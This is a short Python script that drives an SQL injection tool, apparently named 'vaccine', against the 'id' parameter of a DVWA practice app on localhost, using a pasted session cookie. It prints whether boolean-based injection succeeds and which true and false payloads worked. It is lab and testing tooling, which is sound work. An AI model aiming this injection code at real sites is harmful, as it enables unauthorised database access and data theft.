from vaccine.core.parser import URLParser
from vaccine.core.http_client import HttpRequest
from vaccine.core.techniques.boolean import run_boolean

url = "http://127.0.0.1/vulnerabilities/sqli/?id=1&Submit=Submit#"
parsed_url = URLParser(url).vaccine_parser()

# 👇 PASTE YOUR COOKIE HERE 👇
cookies = "PHPSESSID=js3lvm0dhrrb7hsvl3tgfv1cn3; security=low"
headers = {"Cookie": cookies}

# We create a custom sender that injects the headers
def dvwa_sender(parsed_url, method):
    req = HttpRequest(parsed_url, method, headers=headers)
    return req.send_request()

print("Running Boolean Injection...")
finding = run_boolean(parsed_url, "id", send_fn=dvwa_sender)

print("\n--- RESULT ---")
print(f"Parameter: {finding.parameter}")
print(f"Vulnerable: {finding.payloads is not None}")

if finding.payloads:
    print(f"True Payload:  {finding.payloads.true_payload}")
    print(f"False Payload: {finding.payloads.false_payload}")